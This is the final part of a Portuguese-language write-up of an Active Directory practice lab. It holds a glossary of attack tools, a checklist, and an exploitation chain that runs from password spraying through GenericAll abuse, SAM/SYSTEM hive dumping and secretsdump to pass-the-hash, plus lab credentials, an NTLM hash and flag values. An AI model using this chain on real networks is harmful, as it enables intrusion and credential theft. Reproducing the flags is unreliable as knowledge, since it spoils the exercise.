- **Backup Operators** — grupo Windows com `SeBackupPrivilege`; pode ler qualquer arquivo do sistema, incluindo colmeias do registro.
- **SeBackupPrivilege** — privilégio Windows que contorna ACLs de arquivo para operações de backup.
- **SAM (Security Account Manager)** — colmeia do registro com hashes NTLM de contas locais. Localização: `HKLM\SAM`, arquivo: `C:\Windows\System32\config\SAM`.
- **SYSTEM hive** — colmeia do registro com a syskey (chave de boot) necessária para descriptografar o SAM.
- **secretsdump** — ferramenta do impacket que extrai hashes NTLM do SAM/NTDS.dit usando a syskey do SYSTEM hive.
- **BloodHound** — ferramenta de análise gráfica de relacionamentos no Active Directory; identifica caminhos de escalação.
- **SharpHound** — coletor de dados do Active Directory (C#) usado pelo BloodHound. Consulta LDAP e SMB para mapear usuários, grupos, ACLs e sessões.
- **SMB Signing** — proteção que autentica cada pacote SMB, prevenindo relay attacks. Obrigatório em DCs por padrão.
- **Kerberoasting** — ataque que solicita TGS (Ticket Granting Service) de contas com SPN e quebra o hash offline.
- **SPN (Service Principal Name)** — identificador de serviço no AD; necessário para autenticação Kerberos.
- **lsassy** — módulo que faz dump do LSASS remotamente via SMB/WinRM para extrair credenciais em memória.
- **LSASS** — Local Security Authority Subsystem Service; processo Windows que guarda credenciais de sessões ativas.
- **Ligolo-ng** — ferramenta de pivotamento que cria túnel reverso entre Kali e redes internas via agente Windows/Linux.
- **FIFO** — First In, First Out; tipo especial de arquivo Unix (named pipe) que permite comunicação entre processos via `echo > fifo`.
- **DCSync** — técnica que simula um Domain Controller replicando hashes de todos os usuários do domínio via protocolo DRSUAPI. Requer direitos de replicação.
- **Domain Admin** — grupo AD com controle total sobre o domínio, incluindo todos os objetos e DCs.
- **Pwn3d!** — indicador do NetExec de que o usuário tem privilégios administrativos na máquina alvo.

---

## Checklist final

- [x] SMB spray em todas as máquinas antes de qualquer ação
- [x] Perfis de usuários em C:\Users\ identificados (pista para lsassy)
- [x] Arquivos de configuração varridos (connection.sql encontrado)
- [x] Downloads de todos os usuários verificados (Onboarding Document.docx)
- [x] Credencial testada no DC imediatamente ao ser encontrada
- [x] BloodHound executado após acesso ao domínio
- [x] ACL GenericAll confirmada antes de tentar reset de senha
- [x] Grupo Backup Operators confirmado antes de tentar dump do registro
- [x] SYSTEM hive transferido via SMB (não WinRM, que falha para 17MB)
- [x] secretsdump executado com `-sam` + `-system` (d.chambers não tem DCSync)
- [x] Pass-the-Hash confirmado com `(Pwn3d!)` antes de capturar proof.txt
- [x] Flags todas verificadas: CLIENT01 ✓ CLIENT02 ✓ DC01 local ✓ DC01 proof ✓

---

## Cadeia de exploração resumida

```
nxc smb spray → Eric.Wallows admin em CLIENT01 (Pwn3d!)
  → proof.txt CLIENT01: 59db919f45ff7f0bd02747e6f4b97bc7
  → connection.sql → db_user:Password123!
  → lsassy / instância anterior → o.foller:EarlyMorningFootball777
    → nxc spray → o.foller admin em CLIENT02 (Pwn3d!)
      → proof.txt CLIENT02: 5aadf19bfd8d1f860efe95320332d441
      → C:\users\z.thomas\Downloads\Onboarding Document.docx
        → z.thomas:^1+>pdRLwyct]j,CYmyi
          → WinRM DC01 (Pwn3d!)
            → local.txt DC01: 6209f552f2ad2d1ed09d36b7eb9e8968
            → SharpHound → BloodHound
              → [GenericAll] z.thomas → d.chambers (Backup Operators)
                → net user d.chambers 1q2w3e4r /domain (GenericAll abuse)
                  → reg.exe save SAM + SYSTEM (SeBackupPrivilege)
                    → impacket-smbserver → secretsdump
                      → Administrator NTLM: 650836aac5e819c6afb991606f63f5c3
                        → evil-winrm -H (Pass-the-Hash)
                          → proof.txt DC01: dc02cc8486da258ecf71320b05fd979e ✓
```

### Resumo de todas as flags

| Máquina | IP | Usuário | Arquivo | Flag |
|---|---|---|---|---|
| CLIENT01 | 192.168.131.159 | Administrator | proof.txt | `59db919f45ff7f0bd02747e6f4b97bc7` |
| CLIENT02 | 192.168.131.160 | Administrator | proof.txt | `5aadf19bfd8d1f860efe95320332d441` |
| DC01 | 192.168.131.158 | z.thomas | local.txt | `6209f552f2ad2d1ed09d36b7eb9e8968` |
| DC01 | 192.168.131.158 | Administrator | proof.txt | `dc02cc8486da258ecf71320b05fd979e` |
